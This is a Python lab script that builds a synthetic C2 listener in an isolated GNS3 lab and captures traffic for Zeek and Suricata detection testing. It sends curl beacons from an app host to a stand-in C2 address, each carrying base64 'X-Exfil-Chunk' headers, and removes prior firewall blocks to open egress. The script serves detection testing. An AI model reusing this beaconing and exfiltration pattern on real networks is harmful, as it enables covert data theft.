#!/home/demo/multivendor-onboarding-lab/.venv/bin/python
"""GNS3 Live Link Tap & Synthetic Lab-Only C2 Beacon Generator (Auto-Remediation Lab).

Operates strictly inside the isolated local GNS3 lab VM using RFC 5737 subnets:
  - Internal app host: billing-app-01 (198.51.100.138, app-fabric VLAN 250)
  - Synthetic C2 host: ext-client-01  (203.0.113.66:8444, untrust zone)
  - Benign web host:   ext-client-01  (203.0.113.10:8088, untrust zone)
  - Live GNS3 wire tap: Link fw-edge-01 (eth1/2) <-> core-rtr-01 (Gi0/1)
"""
from __future__ import annotations

import argparse
import base64
import configparser
import json
import os
import shutil
import ssl
import subprocess
import time
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
from pathlib import Path

BASE = Path.home() / "zeek-suricata-autoremediation-lab"
PCAP_LIVE = BASE / "pcaps" / "live_tap.pcap"
PCAP_BENIGN = BASE / "pcaps" / "benign_tap.pcap"
PROJECT_ID = "6d2e89e7-4a8b-47b5-b8bb-627ff1516eff"
TAP_LINK_ID = "f9c6e3ad-251c-4878-9ffc-187b53cc2a5a"  # fw-edge-01 <-> core-rtr-01
C2_IP = "203.0.113.66"
C2_PORT = 8444
BENIGN_IP = "203.0.113.10"
BENIGN_PORT = 8088


def _load_env() -> None:
    for p in (
        Path.home() / "multivendor-onboarding-lab" / ".env",
        Path.home() / "netbox-panos-lab" / ".panos_env",
    ):
        if p.exists():
            for line in p.read_text(encoding="utf-8", errors="ignore").splitlines():
                line = line.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                if line.startswith("export "):
                    line = line[7:]
                k, v = line.split("=", 1)
                os.environ.setdefault(k.strip(), v.strip().strip('"').strip("'"))


def _gns3_headers() -> dict[str, str]:
    cp = configparser.ConfigParser()
    cp.read(Path.home() / ".config" / "GNS3" / "2.2" / "gns3_server.conf")
    u = cp["Server"].get("user", "admin")
    p = cp["Server"].get("password", "")
    tok = base64.b64encode(f"{u}:{p}".encode()).decode()
    return {"Authorization": f"Basic {tok}", "Content-Type": "application/json"}


def _gns3_req(method: str, path: str, body: dict | None = None) -> dict:
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(
        f"http://127.0.0.1:3080{path}", data=data, headers=_gns3_headers(), method=method
    )
    raw = urllib.request.urlopen(req, timeout=20).read().decode()
    return json.loads(raw) if raw.strip() else {}


def _docker_cid(substring: str) -> str:
    out = subprocess.check_output(["docker", "ps", "--format", "{{.ID}} {{.Names}}"], text=True)
    for ln in out.splitlines():
        if substring in ln:
            return ln.split(" ", 1)[0]
    raise RuntimeError(f"GNS3 container matching '{substring}' is not running!")


def _pa_api(params: dict[str, str]) -> ET.Element:
    _load_env()
    host = os.environ.get("PANOS_HOSTNAME", "192.0.2.50")
    params["key"] = os.environ.get("PANOS_API_KEY", "")
    ctx = ssl._create_unverified_context()
    data = urllib.parse.urlencode(params).encode()
    raw = urllib.request.urlopen(
        urllib.request.Request(f"https://{host}/api/", data=data), context=ctx, timeout=30
    ).read().decode()
    return ET.fromstring(raw)


def _pa_commit() -> None:
    res = _pa_api({"type": "commit", "cmd": "<commit></commit>"})
    job = res.findtext(".//job")
    if not job:
        print("  -> PA-VM commit: no pending changes")
        return
    for _ in range(75):
        st = _pa_api({"type": "op", "cmd": f"<show><jobs><id>{job}</id></jobs></show>"})
        status = st.findtext(".//job/status") or ""
        if status == "FIN":
            print(f"  -> PA-VM commit job {job} FIN ({st.findtext('.//job/result')})")
            return
        time.sleep(2)


def setup_lab() -> None:
    print("[1/3] Ensuring lab host IPs & synthetic C2/benign listeners on GNS3 Docker hosts...")
    for hname, cidr, gw in [
        ("ext-client-01", f"{BENIGN_IP}/24", "203.0.113.1"),
        ("legacy-app-01", "198.51.100.66/26", "198.51.100.65"),
        ("billing-app-01", "198.51.100.138/26", "198.51.100.129"),
    ]:
        cid = _docker_cid(hname)
        subprocess.run(
            ["docker", "exec", cid, "sh", "-c",
             f"ip addr replace {cidr} dev eth0; ip link set eth0 up; ip route replace default via {gw}"],
            check=True,
        )
    ext_cid = _docker_cid("ext-client-01")
    setup_cmd = (
        f"ip addr add {C2_IP}/24 dev eth0 2>/dev/null || true; "
        "[ -f /tmp/c2.pid ] && kill $(cat /tmp/c2.pid) 2>/dev/null || true; "
        "cat << 'PY' > /tmp/c2_listener.py\n"
        "import http.server, json, threading\n"
        "class C2H(http.server.BaseHTTPRequestHandler):\n"
        "  def log_message(self, *a): pass\n"
        "  def do_GET(self):\n"
        "    b = json.dumps({'c2_ack': True, 'sleep_sec': 2, 'path': self.path}).encode()\n"
        "    self.send_response(200); self.send_header('Content-Type','application/json')\n"
        "    self.send_header('Content-Length', str(len(b))); self.end_headers(); self.wfile.write(b)\n"
        "class BenH(http.server.BaseHTTPRequestHandler):\n"
        "  def log_message(self, *a): pass\n"
        "  def do_GET(self):\n"
        "    b = b'OK benign software mirror'\n"
        "    self.send_response(200); self.send_header('Content-Length', str(len(b)))\n"
        "    self.end_headers(); self.wfile.write(b)\n"
        f"t1 = threading.Thread(target=http.server.ThreadingHTTPServer(('{C2_IP}', {C2_PORT}), C2H).serve_forever, daemon=True)\n"
        f"t2 = threading.Thread(target=http.server.ThreadingHTTPServer(('{BENIGN_IP}', {BENIGN_PORT}), BenH).serve_forever, daemon=True)\n"
        "t1.start(); t2.start()\n"
        "import time\n"
        "while True: time.sleep(60)\n"
        "PY\n"
        "nohup python3 /tmp/c2_listener.py >/tmp/c2.log 2>&1 </dev/null & echo $! > /tmp/c2.pid\n"
        "sleep 1; ip -4 addr show eth0 | grep inet"
    )
    out = subprocess.check_output(["docker", "exec", ext_cid, "sh", "-c", setup_cmd], text=True)
    print(out.strip())

    print("[2/3] Ensuring clean baseline egress rule on fw-edge-01 (removing any prior SOC blocks)...")
    base_xp = "/config/devices/entry[@name='localhost.localdomain']/vsys/entry[@name='vsys1']"
    for xp in [
        f"{base_xp}/rulebase/security/rules/entry[@name='deny-soc-auto-c2-remediation']",
        f"{base_xp}/rulebase/security/rules/entry[@name='deny-soc-c2-beaconing']",
        f"{base_xp}/address-group/entry[@name='grp-soc-auto-remediated']",
        f"{base_xp}/address-group/entry[@name='grp-soc-blocked-c2']",
        f"{base_xp}/address/entry[@name='ioc-auto-c2-203-0-113-66']",
        f"{base_xp}/address/entry[@name='ioc-c2-203-0-113-66']",
    ]:
        _pa_api({"type": "config", "action": "delete", "xpath": xp})

    egress_xml = (
        "<from><member>app-fabric</member></from>"
        "<to><member>untrust</member></to>"
        "<source><member>any</member></source>"
        "<destination><member>any</member></destination>"
        "<source-user><member>any</member></source-user>"
        "<category><member>any</member></category>"
        "<application><member>any</member></application>"
        "<service><member>any</member></service>"
        "<action>allow</action>"
        "<log-end>yes</log-end>"
        "<description>Baseline outbound app-fabric egress (unlicensed PA-VM demo)</description>"
    )
    _pa_api({
        "type": "config",
        "action": "set",
        "xpath": f"{base_xp}/rulebase/security/rules/entry[@name='allow-app-to-untrust-egress']",
        "element": egress_xml,
    })
    _pa_commit()

    print("[3/3] Verifying baseline reachability from billing-app-01...")
    probe_c2()


def _start_tap(prefix: str) -> str:
    cap_name = f"{prefix}_{int(time.time())}.pcap"
    try:
        _gns3_req("POST", f"/v2/projects/{PROJECT_ID}/links/{TAP_LINK_ID}/stop_capture", {})
        time.sleep(0.5)
    except Exception:
        pass
    print(f"[1/4] Starting live GNS3 link capture on fw-edge-01 <-> core-rtr-01 ({cap_name})...")
    _gns3_req(
        "POST",
        f"/v2/projects/{PROJECT_ID}/links/{TAP_LINK_ID}/start_capture",
        {"capture_file_name": cap_name, "data_link_type": "DLT_EN10MB"},
    )
    time.sleep(1.5)
    return cap_name


def _stop_tap(cap_name: str, out_path: Path) -> None:
    time.sleep(1.5)
    print("[3/4] Stopping GNS3 link capture and exporting live PCAP to Zeek + Suricata staging...")
    _gns3_req("POST", f"/v2/projects/{PROJECT_ID}/links/{TAP_LINK_ID}/stop_capture", {})
    time.sleep(1.0)
    src_pcap = Path.home() / "GNS3" / "projects" / PROJECT_ID / "project-files" / "captures" / cap_name
    out_path.parent.mkdir(parents=True, exist_ok=True)
    shutil.copy2(src_pcap, out_path)
    print(f"[4/4] Live GNS3 tap exported -> {out_path} ({out_path.stat().st_size:,} bytes)")


def capture_benign(count: int = 3) -> None:
    bill_cid = _docker_cid("billing-app-01")
    cap_name = _start_tap("soc_benign")
    print(f"[2/4] Sending {count} benign software mirror requests from billing-app-01 (zero C2 traffic)...")
    for i in range(1, count + 1):
        code = subprocess.check_output(
            ["docker", "exec", bill_cid, "sh", "-c",
             f"curl -sS -m 3 -o /dev/null -w '%{{http_code}}' http://{BENIGN_IP}:{BENIGN_PORT}/packages/index.html"],
            text=True,
        ).strip()
        print(f"  [BENIGN #{i}/{count}] billing-app-01 -> {BENIGN_IP}:{BENIGN_PORT} HTTP {code}")
        if i < count:
            time.sleep(0.8)
    _stop_tap(cap_name, PCAP_BENIGN)


def capture_beacon(count: int = 6, interval: float = 2.0) -> None:
    bill_cid = _docker_cid("billing-app-01")
    cap_name = _start_tap("soc_auto_tap")
    print(f"[2/4] Sending 2 benign requests + {count} periodic C2 beacons ({interval}s interval) from billing-app-01...")
    for i in range(1, 3):
        code = subprocess.check_output(
            ["docker", "exec", bill_cid, "sh", "-c",
             f"curl -sS -m 3 -o /dev/null -w '%{{http_code}}' http://{BENIGN_IP}:{BENIGN_PORT}/packages/index.html"],
            text=True,
        ).strip()
        print(f"  [BENIGN #{i}] billing-app-01 -> {BENIGN_IP}:{BENIGN_PORT} HTTP {code}")

    for seq in range(1, count + 1):
        chunk = base64.b64encode(f"billing-db-row-{seq}:synthetic-lab-data".encode()).decode()
        cmd = (
            f"curl -sS -m 3 -A 'BeaconBot/2.6' -H 'X-Exfil-Chunk: {chunk}' "
            f"-o /dev/null -w '%{{http_code}}' "
            f"'http://{C2_IP}:{C2_PORT}/api/v1/checkin?host=billing-app-01&seq={seq}'"
        )
        code = subprocess.check_output(["docker", "exec", bill_cid, "sh", "-c", cmd], text=True).strip()
        print(f"  [BEACON #{seq}/{count}] billing-app-01 -> {C2_IP}:{C2_PORT} HTTP {code} (X-Exfil-Chunk sent)")
        if seq < count:
            time.sleep(interval)

    _stop_tap(cap_name, PCAP_LIVE)


def probe_c2() -> None:
    bill_cid = _docker_cid("billing-app-01")
    for label, url, extra in [
        ("C2_BEACON_8444", f"http://{C2_IP}:{C2_PORT}/api/v1/checkin?host=billing-app-01&seq=99", "-A 'BeaconBot/2.6'"),
        ("BENIGN_WEB_8088", f"http://{BENIGN_IP}:{BENIGN_PORT}/packages/index.html", ""),
    ]:
        p = subprocess.run(
            ["docker", "exec", bill_cid, "sh", "-c",
             f"curl -sS -m 3 {extra} -o /dev/null -w 'HTTP %{{http_code}}' '{url}'"],
            capture_output=True, text=True,
        )
        res = (p.stdout + " " + p.stderr).strip().replace("\n", " ")
        verdict = "ALLOWED" if "HTTP 200" in res else "BLOCKED"
        print(f"  {label:16s} -> {verdict:8s} ({res[:80]})")


def main() -> None:
    ap = argparse.ArgumentParser(description="GNS3 Live Tap & Synthetic C2 Beacon Simulator")
    ap.add_argument("--setup-c2", action="store_true", help="Configure synthetic C2 listener & baseline PA-VM egress")
    ap.add_argument("--capture-benign", action="store_true", help="Tap GNS3 wire with benign mirror traffic only")
    ap.add_argument("--capture-beacon", action="store_true", help="Tap GNS3 wire and send periodic C2 beacons")
    ap.add_argument("--probe-c2", action="store_true", help="Test live C2 vs benign reachability from billing-app-01")
    args = ap.parse_args()
    if args.setup_c2:
        setup_lab()
    elif args.capture_benign:
        capture_benign()
    elif args.capture_beacon:
        capture_beacon()
    elif args.probe_c2:
        probe_c2()
    else:
        ap.print_help()


if __name__ == "__main__":
    main()
